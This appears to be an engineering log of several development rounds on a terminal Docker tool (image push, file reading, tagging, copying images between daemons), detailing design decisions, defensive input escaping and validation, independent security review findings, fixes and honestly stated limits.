`plan.Push(snap, imageID, ref)` refuses, as `NotApplicable`, a missing image, an untagged row
and a reference the image does not carry. The plan is `TierTyped` with the tag as its word, one
`OpPushImage` step pinned to the image ID, `Registry` for display, and the effects of D2.
`Execute` hands a push plan to `executePush` — a plan with a push step and anything else is
refused as an internal error — so its log can say exactly what is known: the generic loop's
"interrupted … the daemon may still complete it" and "the remaining 1 were not attempted" are
wrong for a stream that was attempted and closed. `executePush` refuses read-only **before
the credential is resolved** (no helper runs for a request that will not be sent), then
resolves the credential, then inspects the pin, then sends the request. D2 put the pin first;
the order was swapped after review because a helper can take seconds (its 5 s timeout, a
keychain prompt), and that time must not sit between the pin and the push. Reading a credential
sends nothing; the pin is now the last request before the push
(`TestExecutePushCredentialBeforePin`). Cancel logs the D6 line; a refusal logs the daemon's
words and "the local image and tag are unchanged" — and, when the connection broke rather than
the daemon refusing, that whether the remote tag moved is not known; success
logs the digest, the layers uploaded and already present, and the same unchanged line. Every
daemon-supplied string in the log and the status is passed through `escape.Name`
(`TestExecutePushRefused` sends an ANSI sequence in the registry's refusal).

### P4 — Decisions taken where the plan left room

- **A changed credential source is not sent.** D3 resolves the credential again when the job
  starts, so a `docker login` between the dialog and Enter is honoured — and it still is, from
  the same source. If the configuration now names a *different* source than the one the
  dialog showed (none → `auths`, `auths` → a helper), the job stops before the request: the
  operator confirmed a source, not whatever replaced it. This is stricter than the design and
  consistent with the pin.
- **TLS that does not verify the daemon is warned about too.** D5 names unencrypted `tcp://`;
  the dialog also warns when the daemon's certificate is not verified, because the credential
  could then reach an impostor. A verified TLS link, a unix socket and an SSH tunnel get no
  warning. Neither warning blocks.
- **The registry and the login are identity lines.** They sit with the image and the daemon at
  the top of the dialog, which never scrolls, rather than among the effects. The login line is
  `none found` when there is no credential, and a warning then says the registry may refuse.
- **The untagged refusal happens at the key.** `p` on an untagged row says so in the status
  line without reading a snapshot; `plan.Push` refuses it again for any other caller.
- **`--no-registry` is checked at the action**, after read-only (whose message wins when both
  apply) and before any request; the push plan itself knows nothing of the flag.
- **The fake's push** (`POST /images/{name}/push`) refuses a missing tag query as "all tags"
  with 400, answers a tag it does not have with the daemon's 404 `No such image: <ref>`, streams
  `The push refers to repository […]`, per-layer progress and the final digest and `aux`, keeps
  uploaded layers per repository (a second push says `Layer already exists`), and never changes
  the image store. `RefusePush` and `RequirePushAuth` stand in for a denied namespace and a
  registry that wants a credential; `fake-dockerd -refuse-push` exposes the first to the
  cross-check.
- **The cross-check never reads the operator's Docker configuration.** The whole script now
  exports a private `DOCKER_CONFIG` holding one `auths` entry. Before this round its `pull` and
  `create` steps used the caller's configuration, so a configured keychain helper could send the
  operator's Docker Hub credential to the fake (in memory only, but sent all the same); review
  found it, and it is fixed here. Because an `auths` entry is present, the CLI never falls back to
  a system keychain helper.
- **The helper runs when the dialog opens.** D3 resolves the credential once to name its
  source, which runs a configured helper (and may show a keychain prompt) on `p`, even if the
  dialog is then dismissed. `registry.CredentialSource` could name the source without running
  it, but a broken helper would then surface only after the operator typed the tag. The design's
  choice is kept: a failing helper is a refusal in the dialog, before any consent. The secret is
  discarded at once; only the source is kept.

### P5 — Independent review

An independent security review of the diff (a separate agent given the code and the
requirements, not these conclusions) found nothing critical or high. Its five confirmed
low/info findings were all acted on: the credential/pin order (P3), short secrets (P2), the
cross-check's use of the caller's configuration (P4), the broken-connection line (P3), and
tests that claimed more than they showed — read-only and `--no-registry` now use a counting
credential helper and assert it never ran, and a helper that fails only when the job reads the
credential again is driven for real (`TestPushRefusals`, `TestPushCredentialSources`). Also
acted on from its notes: the layer cap and the tag check on the reported digest (P1). Not
acted on: a daemon that quotes a *transformed* credential (a Basic header, a truncated or
JSON-escaped copy) is not caught by exact-match scrubbing; no daemon is known to do so.

### P6 — Round twenty-three: what was run

See docs/TESTING.md, round twenty-three, for the commands and their results.

`make e2e` was not green on this machine, before or after this round: see TESTING.md. Task 5.3
of the change is therefore left open rather than ticked.

## Round twenty-four — reading one file of a container

The request: answer "what is in this file?" without leaving the desk. The change is the
OpenSpec change `view-file-contents`: a proposal, a delta to `files-explorer` (its "no file
contents, ever" rule becomes "contents only on request, from a container, bounded and never
kept"), a design (its D1–D6) and tasks. It is the first time the desk draws bytes a container
chose, so most of what follows is about what those bytes can and cannot do.

### A1 — Enter on a container's file is the reader; an image's file is refused

`Enter` in the Files view now asks first what the row is (`filesEnter`, `internal/ui/reader.go`):
a regular file of a container opens the reader; a symlink, hard link, device, FIFO, another
archive type, or a path the container deleted (or one beneath a deleted directory) is named on
the status line and nothing is sent; a directory, or no row at all, is what `Enter` was. An
image's regular file says image files are not read and names the two ways to see one — a
container made from the image, or the saved archive — because the only request that could
answer is the whole archive again (the design's non-goal).

The refusals are the status line's, not a reader opened to say no: the tree stays where it is
and the sentence ends "Nothing was sent", as the copy keys' refusals do.

### A2 — A path the change list alone names is asked for, and the answer decides

The spec says two things that meet in one row: an entry whose type is unknown is refused, and
an added regular file opens before the image's tree is built. The daemon's change list never
says what a path is — every added path, and every changed one while the tree is unread, has no
type. Refusing them would make the second requirement unreachable; asking a second request
for the type (`HEAD …/archive`) would break "its only request is the archive `GET`".

So for exactly those rows the one `GET` is sent and its answer decides, twice: the daemon's
stat, which arrives in the response's headers before any of the archive, and then the tar
header. Anything but a regular file is refused there, with what was received, and not a byte
of it is read. The daemon does not follow a path's last element (it archives a link as a
link), and if one did, the header's type would say so. "Unknown type, refused" is kept for
what the index *does* type and cannot name (`TypeOther`: a socket, an entry type the archive
does not define).

### A3 — `a` reads the image's archive from any row

Before this round `Enter` on any row read the image's archive when it had not been read. Now
`Enter` on a file row is the reader, so a container whose change list is one file at the root
(`A /app.log`) would have had no row left to press `Enter` on: a regression the plan did not
foresee. `a` reads the archive from any row while it is unread, the footer offers it beside
`⏎ read the file`, and `Enter` on a directory or an empty list is unchanged. This is one key
beyond the proposal, added so that nothing that worked stops working.

### A4 — One entry, a regular file, with the path's own name

`readContainerFile` accepts an answer only if the stat names the path's last element and says
regular, the archive's first header is `TypeReg` with exactly that name (no `./`, no path) and
a size that is not negative, and — when the file was read to its end — the archive then ends.
A file cut at the bound is not read on to look for a second entry: that would be the megabytes
the bound exists to spare, and what was shown is the verified first entry either way. Every
refusal names what was received, escaped; the stream is closed on every path (a test asserts
it for each of twenty answers).

### A5 — The preview is pure, bounded in the file's own bytes, and all-or-nothing

`files.ReadPreview` (D3) reads at most 1 MiB plus one byte — the extra byte tells a file that
ends at the bound from one that goes on, whatever size the header claimed — keeps 10,000 lines
and 2 KiB of each, and reports each cut separately. The bounds count the file's bytes before
escaping. Text is valid UTF-8 with no NUL in what was read; a cut that falls inside a
character does not make text binary. Binary carries no bytes and no hex. A stream shorter than
its header's size, a reader's error and a cancellation return an error and an empty preview:
the reader never claims bytes it did not get.

### A6 — Contents are made inert, and so, now, are reordering characters in names

A file's text is escaped before it is stored for drawing: every C0 control and `DEL` as
`\xNN`, a lone carriage return as `\r` (one before a newline is dropped), C1 controls and the
characters that reorder what is drawn around them — bidirectional marks, embeddings, overrides
and isolates, the line and paragraph separators, the byte order mark — as `\uNNNN`; tabs
become spaces. A backslash is *not* doubled, unlike in a name: this is text to be read, not an
identifier to be told apart from another, and a shell script full of `\\n` would be a lie.

Writing the end-to-end test found that `escape.Name` let a bidirectional override through: a
path named `exe<U+202E>gnp.txt` was drawn, and exported, reordered. That is not a terminal
escape, but it is the same promise ("a name cannot read as another"), so `escape.Name` now
escapes the same set (`escape.Reorders`; widened in A9), with a test over every code point. Names with
such characters now show `\u202e` on screen and in exports where they showed the raw
character; no other name changes.

### A7 — Nothing is kept, and the job says only counts

What was read lives in `filesState.rd` and its text view. Closing the reader drops the
pointer; a read still running is cancelled and its hand-over (`readerRun`) is marked dropped,
so a job that finishes after the reader closed delivers nothing, and a delivered result is
moved out of the hand-over, not copied. The job's title, target, status, log and error hold
the escaped path, sizes, line counts and bounds — never a line of the file; a daemon's error
message is escaped before it is repeated. The index, the filter and the export are untouched
code paths, and tests assert the contents are in none of them.

### A8 — The reader replaces the tree's box, so nothing behind it can be reached

While `rd` is set, `onFilesKey` and `onMouse` hand everything to the reader before any of the
tree's own handling, the frame draws `readerBox` in place of `filesBox`, and the hit map holds
the overlay's box alone — no tree row, no filter line. `?` still opens the key list (a dialog
above the reader; closing it returns to the reader), since it is the footer's standing offer
and acts on nothing. The header is fixed above the text; on a short terminal it is cut from
the bottom so the text keeps three rows. Wrapping is on when the reader opens, because a 2 KiB
line is otherwise mostly off screen; `w` toggles it.

### A9 — Independent review

An independent security review of the diff (a separate agent given the code, the requirements
and the threat model — hostile file contents, names, archive headers and daemon messages — not
these conclusions) found nothing critical, high or medium. Of its five low/info findings, three
were acted on:

- **Invisible format characters.** The first version escaped the bidirectional controls and
  line separators only; zero-width spaces and joiners, the soft hyphen, the deprecated format
  characters and the tag block were drawn raw, in contents and in names. `escape.Reorders` is
  now every format character (Unicode `Cf`) and the two separators, shown as `\uNNNN` or
  `\UNNNNNNNN`, and both sweeps cover every code point. The cost is stated: a zero-width
  joiner inside an emoji sequence, or a zero-width non-joiner in Persian text, is shown as its
  escape. Safe over pretty, as for C1 controls.
- **A daemon switch orphaned a running read.** `switchTo` rebuilds the model; the read's job
  kept running and delivered into a hand-over nothing referenced. `switchTo` now closes the
  reader first: the job is cancelled and its hand-over dropped
  (`TestReaderIsDroppedWhenTheDaemonChanges`).
- **A megabyte of daemon error was wrapped on every frame.** Every string the daemon or the
  archive chose that the reader repeats in a sentence — its error message, a stat's name and
  link target, a header's name and link name — is now kept to 400 bytes before it is escaped,
  and says it was cut (`TestReaderRepeatsOnlyASentenceOfWhatTheDaemonSays`).

Not acted on, and stated as limits:

- **Combining marks.** A line with stacked combining marks or variation selectors beside wide
  characters can wrap to a row a cell or two wider than the box, which the box then cuts with
  a visible `…`. No byte is altered and nothing reaches the terminal raw; escaping every
  combining mark would mangle ordinary decomposed text. `w` (no wrap) and `o` (copy out) show
  such a file another way.
- **An archive of headers without end.** A daemon that streams extended headers forever keeps
  the read job reading (memory stays bounded: one header at a time, 1 MiB at most). There is
  no deadline on the read, since a slow link is not a failure; `c`, Esc and the Jobs pane
  cancel it.

It confirmed as sound: the two-step type and name check, the stream closed on every path,
retention (the job's output, the export, the index), read-only, and input consumption.

### A10 — Round twenty-four: what was run

See docs/TESTING.md, round twenty-four, for the commands and their results.

## Round twenty-five — tagging and untagging an image

The request: give an image another local name, or take one away, without leaving the desk. The
change is the OpenSpec change `tag-or-untag-image`: a proposal, a delta to `image-operations`
(four added requirements), a design (its D1–D6) and tasks. It was applied without the operator
in the loop — "where you would ask, decide and record" — so the decisions taken where the plan
left room are all in J5. Two facts shape the rest: Docker moves a tag another image holds
without a refusal, and removing an image's last reference deletes the image.

### J1 — One local engine mutation, checked before a request is built

`Engine.TagImage(ctx, source, target)` is moby's `ImageTag`: one `POST
/images/{source}/tag?repo=…&tag=…`, `:latest` filled in by the client for a target without a
tag, nothing else in the query. The read-only wrapper refuses it, and
`TestReadOnlyCoversEveryMutation` now counts 24.

The client library writes the source into the request path as it is, unescaped. Its own check
(`reference.ParseAnyReference`) already keeps a path or a query out, but the engine does not
lean on a library's check for that: `checkTagRequest` refuses an empty source or target, any
white space or control character in either, a source that is neither an image ID nor a
reference, a target that is not a named reference, and a digest target — each with "nothing
was sent", and each before the client is called. Twelve such shapes are tested to produce zero
requests.

### J2 — The fake moves a tag the way the daemon does, and says so in a log

`POST /images/{name}/tag` on the fake resolves the source (ID, reference or prefix), reads
`repo` and `tag` as the daemon does (a digest in `repo` is a 400, a missing tag is `:latest`),
removes the target from every other image, appends it to the source unless it is already
there, answers 201, and emits the image `tag` event with the image's ID and the reference. A
missing source is the daemon's 404. `TagRequests()` records, for each served request, the
source as sent, the image it resolved to and the image the tag was moved from — the witness
the UI tests use for "by ID" and "this move, and no other". The route is matched before
`history`/`json`, on the last path segment, like push. `scripts/cli-crosscheck.sh` gained a
`== tag` section: eleven checks with the real `docker tag` and `docker rmi`, including the
silent move.

### J3 — A tag is a plan of one step, built from the list the form showed

`plan.ImageTag` builds a `TierForm` plan with one `OpTagImage` step: `ID` is the image's ID,
and `Tag` (`TagStep`) carries the normalised target and `Owner`, the ID of the image the
target named in the snapshot it was built from ("" for none). Every other plan is built from a
fresh snapshot at the moment of the action. This one is deliberately built from the image list
the form was drawn from (`m.snap`): the requirement is that the job refuse a target that
differs "from what the form showed", and a fresh snapshot would record what the daemon says
now — a move nobody read would then pass the job's check. The job's own inspect is the fresh
look.

`executeTag` (reached through `plan.Execute`, like every request) inspects the target
immediately before tagging:

| the form showed | the target names now | the job |
| --- | --- | --- |
| no image | no image | tags (a create) |
| no image, or image B | this image | sends nothing, succeeds, says nothing needed doing |
| image B | image B | tags (the move that was shown), and logs it |
| no image, or image B | image C | **fails: "the target changed … nothing was tagged"** |
| image B | no image | tags (a create: nothing moves), and logs that B lost it |

An inspect that fails for any reason other than "no such image", or that succeeds without an
image ID, is a refusal: only the daemon's 404 means the target is free. It refuses, with
"nothing was sent", a step without its target, a source that is not
`sha256:` and 64 hex digits, and a target that is not its own normalised form; and it returns
`ErrReadOnly` before the inspect, so a read-only engine sees no request at all. The source
needs no pin: it is an ID.

### J4 — Untag is the removal plan's untag, with the refusals in front

`plan.ImageUntag` refuses, as `NotApplicable` (a status line, no dialog): a missing image, an
untagged row, a reference the image no longer has, a digest reference, a reference that does
not read back as itself, and the image's last reference — "removing it would delete the
image … use d remove". Otherwise it calls `ImageRemove` and insists the result is what an
untag must be — one step, the reference as its ID, pinned to the image, `KeepsData` — before
retitling it (`Untag image` / `untag image`) and making the typed word the tag. Nothing about
the request or its guards is new: `checkImagePin` refuses a reference that moved or became
the last one, exactly as for `d` on a multi-tagged row. Its refusal of a moved reference now
begins "the tag moved:", the words the requirement and the push job use.

### J5 — Decisions taken where the plan left room

- **Surrounding blanks are trimmed; any other white space is refused.** The pull form trims
  too. A control character anywhere is refused with the same sentence.
- **Image B → no image goes ahead.** The design's D3 refuses when the target "now exists and
  names a different image"; a target the shown holder has since lost is a plain create, moves
  nothing, and is logged as such. The requirement's scenarios (absent → C, B → C) both refuse.
- **A move must have been on screen before Enter can make it.** The tag form, like the pull
  form, takes Enter as soon as a name is typed — the operator typed the whole value. But a
  move is the one outcome that takes something from another image, and its warning appears
  only with the last character typed, or when the image list (which refreshes under an open
  form) changes what the target names. The form records when it first named this holder for
  this target; when the holder is another image, an Enter within the arming delay — the
  quarter second every confirmation has — keeps the form open and says the warning has only
  just appeared. A create is not held up. (The first version guarded only a holder that
  changed under an unchanged target; the independent review showed that typing a held target
  and pressing Enter in one motion moved the tag unread — J6.)
- **"Already names this image" keeps the form open.** Enter sends nothing and says so; the
  operator can type another reference or press Esc.
- **`u` on a digest reference is refused, pointing to `d`.** The typed word is the tag, and a
  digest reference has none. `d` on such a row is already an untag when other references
  remain.
- **Only a reference that reads back as itself is untagged.** The reference goes into the
  request path and its tag is what the operator types; both come from the daemon's list. One
  that `NormalizeTag` would rewrite or refuse (a long-form name, upper case, a path, an escape
  sequence) is refused, escaped. Docker lists familiar names, so nothing real is lost.
- **Only an ID of the daemon's own form is a tag's source** (`sha256:` and 64 hex digits). The
  plan refuses any other with "nothing was sent"; the job checks again.
- **`t` and `u` join the hint line after `X prune`.** With two more hints the Images line no
  longer fits `U upstream` at 140 columns (it is cut with `…`, as hints always are when the
  line is short; it fits at 150). `?` and the action menu list everything.
- **Push's untagged-row refusal now points to `t`** ("t gives it a local tag first") instead
  of saying the desk never retags, which stopped being true of the desk — a push still never
  does.
- **The end-to-end session runs under `--no-registry`,** so that flag's "both stay available"
  is proven in the real binary, not only in the model.
- **Not done:** no "tag and push" shortcut, no retagging of several references, no tag from
  the Repository view, no untag of the last reference under any confirmation.

### J6 — Independent review

An independent security and correctness review of the diff (a separate agent given the code,
the requirements and the threat model — a hostile daemon's IDs, references and messages; races
between what was shown and what is sent; typed-ahead input — not these conclusions) found
nothing critical or high. Its four findings were all acted on:

- **Medium: a move could be made before its warning was readable.** Typing a target another
  image holds and pressing Enter at once started the job; the guard covered only a holder that
  changed under an unchanged target. Fixed as J5 describes
  (`TestTagMoveTypedAndEnteredAtOnceIsNotTaken`).
- **Low: the untag confirmation drew the image's other references unescaped.** `u` validated
  the reference being removed, but "still referenced as …" joined the others as the daemon
  listed them. `ImageRemove` now escapes every reference it names — which also covers `d` on a
  multi-tagged row, where the same line had always been raw (`TestImageUntagPlanOtherReferences`).
- **Low: the recorded holder's ID reached the job log unchecked.** Only the source was held to
  the daemon's ID form. The plan now refuses a holder whose ID is not `sha256:` and 64 hex
  digits, the job refuses such a step, and the IDs `checkImagePin` and the tag job repeat from
  an inspect answer are escaped (`TestImageTagPlanRefusesAnOddHolder`, two more malformed steps).
- **Low: a digest reference counted as "another reference" for `u`.** A daemon that lists
  `repo@sha256:…` among an image's tags drops it with the repository's last tag, and the image
  with it. `u` now needs another *tag*: the plan refuses otherwise ("only tag"), and the step
  carries `KeepsTag`, which has `checkImagePin` refuse if only digest references remain beside
  the one being removed. `d` is unchanged: its dialog says what it is
  (`TestImageUntagPlanOtherReferences`, `TestExecuteUntagRefusesWhenOnlyADigestReferenceRemains`).

Stated as a limit, not fixed: the window between the job's inspect of the target and the tag
request. The Engine API has no compare-and-swap for a tag; the form says "checked again just
before the request", which is what happens, and claims nothing stronger.

It confirmed as sound: the source is always the image's ID, with no path or query reachable
through source or target; the job's table (J3) in every row, an empty holder never matching a
present one; a stale image list failing safe in both directions; the owner lookup across long
and short reference forms; read-only refused at the key, in the form, in the job before its
inspect, and in the engine; a selection refused; no registry request and no force on either
path; and untag's fresh snapshot, exact match, pin and last-reference refusals.

### J7 — Round twenty-five: what was run

See docs/TESTING.md, round twenty-five, for the commands and their results.

`make e2e` was not green on this machine, on this branch or on an untouched checkout of `HEAD`,
and one reader test from round twenty-four is flaky under the race detector on both: see
TESTING.md. Task 5.3 of the change is therefore left open rather than ticked.

## Round twenty-six — copying an image between daemons

The brief was the OpenSpec change `copy-image-between-daemons`: Images' `C` copies the
highlighted image from the focused daemon to another connected daemon of the session, by
streaming the source's archive into the target's load — no file, no registry. It was applied
without the owner in the loop ("where you would ask, decide and record"), with the instruction
to test and review it as QA and security would. The change's own decisions D1–D11 (design.md)
were implemented as written; K1–K4 restate them against the code, K5 is everything decided
where the plan left room or turned out to be wrong, K6 is the review, K7 what was run.

Two facts shape it. Docker has no conditional load: a tag the archive carries is created or
**moved** on the target without a refusal. And the two daemons need not agree on what an
image is called: a classic store names it by its config's digest, a containerd store by its
manifest's.

### K1 — One new engine mutation, decoded and bounded here (D7, D2)

`Engine.LoadImage(ctx, content, platform, progress)` is moby's `ImageLoad`: one `POST
/images/load?quiet=0` with a raw `application/x-tar` body, and `platform` only when the
daemon's API is 1.48 or newer (the same guard `SaveImage` has; an older daemon would make the
library refuse to send). The read-only wrapper refuses it without reading a byte of the
archive, and `TestReadOnlyCoversEveryMutation` now counts 25.

The library returns the answer as a plain reader, so the engine decodes it: one JSON message
per line, `errorDetail`/`error` ending the load as an `*engine.Error` in the daemon's words,
"Loaded image: …" and "Loaded image ID: …" lines collected, and a line that is not JSON passed
on as text rather than treated as a failure. Because the answer is a hostile daemon's to
write, it is bounded: a message longer than 1 MiB ends the load with an error instead of being
buffered, at most 64 references and 64 IDs are kept, and every string passed on is cut at
4 KiB. A cancelled context is returned as the context's error whichever way the stream ended.
The method takes no identifier, so there is no path or query for anything to reach.

### K2 — The plan is data; two engines meet only in its executor (D5, D6, D9)

`plan.CopyImage(snap, source, destination)` is pure: it takes the source daemon's snapshot, the
source's inspect of the image, and what the target answered for the name the copy will carry.
It builds a typed plan — the word is the tag, or the short image ID — with one `OpCopyImage`
step, the pin, and both daemons' identities as text and session keys. No engine is stored in
it. It is blocked when the target could not be read or already holds the same build, and warns
when the load will move a tag another image holds there, naming that image's short ID.

`plan.ExecuteCopy(ctx, src, dst, p, run)` is the only place an image crosses daemons. In
order: read-only refused before any request; the source reference inspected and required to
name the pinned ID as the platform shown; the target inspected and required to hold under that
name exactly what the dialog recorded; `SaveImage`'s reader handed to `LoadImage` through a
counting reader; then the target inspected and compared with the source. `plan.Execute`
refuses a copy plan — and any plan with a copy step in it — before it sends anything, and
`Plan.Runnable` is false for a copy step without its specification or beside another step.

### K3 — One job on two daemons (D8)

`jobs.Manager.StartOnPair(target, source, …)` records one job under the target with the
source in `Job.From`. `CloseDaemon` and `RunningOn` match either, under the lock `StartOn`
takes, so `Session.Remove` refuses the source or the target of a running copy and names it,
and a copy cannot start once either is being removed. The Jobs pane and the status line say
`on <target> from <source>`; single-daemon jobs are drawn as before (`@name`).

### K4 — The gates are the existing ones (D4, D10, D11)

`C` is `mutating` and `needsRow` without `setCapable`: `invokeOn` refuses read-only and a
selection before the chooser opens. The chooser is the generic picker with two additions —
an item can be `disabled` with a `reason` (drawn dim, Enter and a second click ignored), and
the highlighted item is shown in full beneath the list. The target is identified by its
session key; both engines are looked up when the job starts. Nothing refreshes the unfocused
target's lists: its own event stream marks them dirty.

### K5 — Decided along the way

- **The design's names were taken.** `internal/plan/copy.go`, `copy_test.go` and the type
  `CopySpec` already exist: they are the copy *into a container* (round eighteen). The new
  code is `imagecopy.go`, `imagecopy_exec.go` and `imagecopy_test.go`, the specification is
  `ImageCopySpec`, and the plan's field is `Plan.ImageCopy` (not `Plan.Copy`, which would sit
  beside the unrelated `Step.Copy`). While applying the change the existing `copy.go` was
  overwritten once by mistake and restored from git, byte for byte, before anything else was
  built on it.
- **`CopyImage` takes two structures, not five arguments.** The tasks named
  `CopyImage(snap, imageID, ref, platform, destination)`. Deciding "already present" needs
  the source's whole inspect (see the next point), and the dialog needs the source daemon's
  identity, so it is `CopyImage(snap, CopySource, CopyDestination)`.
- **The verification compares the config as well as the layers and platform.** D9 asked for
  ordered diff IDs and platform. Two builds can share every layer and differ in what they
  run, and an image with no layers has no diff IDs at all, so `SameBuild` also compares the
  command, entrypoint, user, working directory, environment variable *names*, exposed ports
  and labels — all read from the image config, which is the same document in either store.
  Empty and absent compare equal. The image ID, creation time, size and history are not
  compared: stores differ on them. The same function decides "already present" before the
  dialog, so that is a statement about content too, not about IDs.
- **A row with only a digest reference is copied by ID and arrives untagged.** A digest names
  content; saving by it yields an archive with no tag, and the typed word would have been a
  digest. It is treated exactly as an untagged row, and the dialog says so.
- **Only names the desk can state exactly are sent.** The tag must read back as itself through
  `NormalizeTag`, and the image ID must be `sha256:` and 64 hex digits, before either is put
  into a request to *either* daemon — the dialog's read of the target included
  (`plan.CopyName`), and again in the executor (`checkCopyPlan`). A reference comes from one
  daemon's list and is sent to the other: this is what keeps a hostile source from choosing a
  path or a query on the target.
- **An untagged copy is found on the target by the target's own words.** The target may give
  the build another ID than the source's, and there is no tag to ask by. The executor asks for
  the IDs in the target's "Loaded image ID" lines first (only those in the daemon's ID form,
  at most four), then for the source's ID.
- **A target that changed since the dialog is refused, even if it now holds the build.** D9
  says "refusing if its owner changed since the dialog". If another client loaded the same
  image meanwhile, the job says *the target changed* and sends nothing; pressing `C` again
  then shows "Already present". Nothing is assumed about a state nobody was shown.
- **The source's failure is told from the target's.** The HTTP client reports a body that
  failed to read as a failure of the request it was the body of. The counting reader remembers
  the source's own read error, and the job names the source when there is one, the target
  otherwise — "refused or failed the load", or "became unreachable" for a transport error —
  each with the bytes streamed so far.
- **The dialog re-judges itself.** A confirmation is modal, but the session can change under
  it (a daemon dropping, a removal from another path). The plan is drawn and its keys handled
  through `livePlan`: a target that left the session or lost its daemon, a source no longer
  focused, or a session that became read-only blocks it — "The target is gone" — and leaves
  only Esc. The same check runs once more when the job would start.
- **Both ends are named in full in the dialog, by name only in its sentences.** `daemonLines`
  became `endpointLines` with the label, name, endpoint, context and link as parameters; a
  copy's identity block is `from` and `to`, each wrapped and never cut, then the platform and
  the tag carried. The effects below use the session names, which keeps the confirmation
  readable at 80×24 with the longest socket path a unix socket allows (tested).
- **`From` is escaped where it is drawn.** A job's daemons are endpoints the operator wrote,
  but they are drawn in the Jobs pane, the status line and the job's output: `jobPair`
  escapes both.
- **A pre-existing injection path was closed.** The header's `Engine <version> on <name>` and
  the "connected (Engine … on …)" notice drew the daemon's own `/info` answers raw, so a
  hostile daemon — more likely now that a second one is part of an action — could send
  control sequences to the terminal. Both are escaped (`TestCopyEscapesTheTargetsOwnName`).
  This was outside the change's task list and was fixed because it was found by this round's
  tests and is three lines.
- **The fake's size-only images do not copy, and the documents say so.** The fake daemon
  describes most seeded images by a size and a name: their inspect lists two derived layers
  while their archive is a stand-in fixture with one. A real daemon cannot disagree with
  itself like that, and making the fake agree would change the layers, sizes and golden files
  of fifteen rounds. A copy of such an image loads and then fails verification — correctly:
  the content is not what the source's inspect said. Tests and captures use images seeded
  from one fixture (`SetImageFixture`), the demo's `acme/report:1.4` among them, and README's
  "Trying it safely" names it.
- **The fake's load is a classic store.** It names the loaded image by its config's digest,
  whatever the saving daemon called it, so every copy in the tests is a cross-ID copy; it
  takes the config's diff IDs at their word and does not unpack layers.
- **Not done:** no multi-platform or all-tags copy, no retag, no selection, no resume, no
  adding a context from the chooser, no refresh of the target's lists from the job, and no
  removal of an image that failed verification — the job names what the target holds and
  leaves it there; deleting was not asked for.

### K6 — Independent review, and the archive guard it led to

An independent security and correctness review of the diff — a separate agent given the code,
the requirements and the threat model (either daemon hostile: its IDs, references, platform
strings, messages and name; races between what was shown and what is sent; read-only;
resource exhaustion; truthfulness; concurrency; no local file and no registry), not these
conclusions — found nothing critical or high. Its one medium and four low findings were all
acted on:

- **Medium: a hostile source could create or move tags on the target that nobody was shown,
  and the job still ended ✓.** The archive is whatever the source sends, and `POST
  /images/load` applies every image and every reference in it. The pin, the target re-check
  and the verification all concerned one name; an archive carrying `postgres:16` beside it
  would have moved the target's `postgres:16` silently, against the dialog's "sends no other
  tag". Fixed in two layers.
  **The archive guard** (`internal/plan/imagecopy_guard.go`): every piece of the stream is
  read by a tar parser before it is handed to the target's request. Layers are skipped; the
  three files a daemon takes names from are read whole — Docker's `manifest.json` (exactly
  one image, no `RepoTags` but the confirmed one), the OCI layout's `index.json` (no
  `io.containerd.image.name` or `org.opencontainers.image.ref.name` but the confirmed
  reference, or its tag alone), and the legacy `repositories`. For an image that arrives
  untagged, any name at all is refused. Also refused: a naming file that is a link or not a
  regular file, any entry placed through a link (a daemon that unpacks the archive would
  follow it), a naming file in another letter case, one over 8 MiB, an archive that is not a
  tar or ends early, and non-zero data after its end. The refusal comes *before* the piece
  holding the last byte of the file at fault is passed on, and the read then fails, which
  breaks the target's request off: it never holds a complete archive. The parser runs beside
  the stream and the two meet under one lock — a piece is released only when the parser has
  read it through and asked for more — so there is no window in which a piece is forwarded
  while still being judged (`TestArchiveGuardRefuses`: 27 shapes × 7 piece sizes, each
  asserting how many bytes were handed on).
  **The target's own account**: after a clean load, every "Loaded image: …" reference the
  target reported is held to the same rule; one beyond the confirmed reference fails the job
  and says references there may have been created or moved.
- **The guard's first rule for `index.json` was wrong, and only a real daemon showed it.** It
  required one image (one digest). The read-only check against a real daemon (Docker 29.10,
  containerd image store) refused every archive: saved for one platform, such a daemon lists
  the platform's manifest *and* the attestation manifest that refers to it
  (`io.containerd.manifest.subject`), unnamed. An unnamed descriptor creates or moves no
  reference, so the rule now judges names, not the number of descriptors; an archive of
  that exact shape is a unit test, and `TestRealDaemonImageCopyGuardReadOnly` (GETs only)
  passes archives the real daemon saves by tag and by ID and sees them refused for a
  different confirmation. What this leaves possible: a hostile source can add *unnamed*
  manifests, which a containerd target keeps as untagged images. No name is created or moved;
  it costs the target disk, as any image the operator chose to copy from that source could.
- **An untagged copy is looked for under the IDs the archive carries.** Found while reading
  the real archives: the source's ID (an index digest), the ID a containerd target gives the
  platform's manifest and the ID a classic target gives the config are three different
  strings. The guard notes the digests `index.json` lists (not the attestation's) and the
  config `manifest.json` points at; the verification asks the target for those, after the
  target's own "Loaded image ID" lines and before the source's ID — each only in the ID form,
  and whatever answers is still held to `SameBuild`.
- **Low: the platform reached the target's query unvalidated.** The client encodes it, so no
  injection was found, but it is the source's string sent to the target. A platform whose OS,
  architecture or variant is not at most 32 letters, digits, `.`, `_` or `-` is refused when
  the plan is built and again in `checkCopyPlan`.
- **Low: "verified … the same 0 layers".** An image without layers has nothing its content can
  be told by. The job now says only the platform and config were compared.
- **Low: a shared `*Error` value was completed in place** by `mobyEngine.wrap` (the
  oversized-message error). It is made anew each time.
- **Low: a source that ended its archive early was blamed on the target.** The guard knows
  where a tar ends: a stream that stops before it is the source's failure, by name.
- **Info:** `checkCopyPlan` now also requires the typed tier and a word; the job output's
  single-daemon line escapes its endpoint like the two-daemon lines.

Stated as limits, not fixed. Between the job's inspect of the target and the daemon's own
load there is no lock: the Engine API has no conditional load, so another client moving the
target's tag inside that window is not noticed — the dialog says the tag may be moved. A
hostile *target* can lie about anything it is asked afterwards; the verification is evidence
about an honest target, not a proof against a dishonest one. And no archive was loaded into a
real daemon: the test guard forbids a mutation on anything but the fake, so the real daemon's
side of `POST /images/load` is known from Docker's documentation, from the real CLI driving
the fake, and from real archives read through the guard — not from a real load.

It confirmed as sound: every name sent to either daemon is a `sha256:` ID or a tag that
round-trips `NormalizeTag`, validated before the dialog's read and again in the executor;
every daemon string traced into a log, status, error, dialog or picker is escaped or a
validated identifier; read-only is refused at the key, the menu and the mouse (all through
`invokeOn`), in the live check, in the executor before any request and in the engine;
`plan.Execute` cannot run a copy step; the dialog and the executor classify every case the
same way; the bounds on the load stream; one cancellable context over both requests with both
closed on every way out; ✓ only after an inspect that matched; the job manager's single lock
over both daemons of a pair.

### K7 — Round twenty-six: what was run

See docs/TESTING.md, round twenty-six, for the commands and their results.

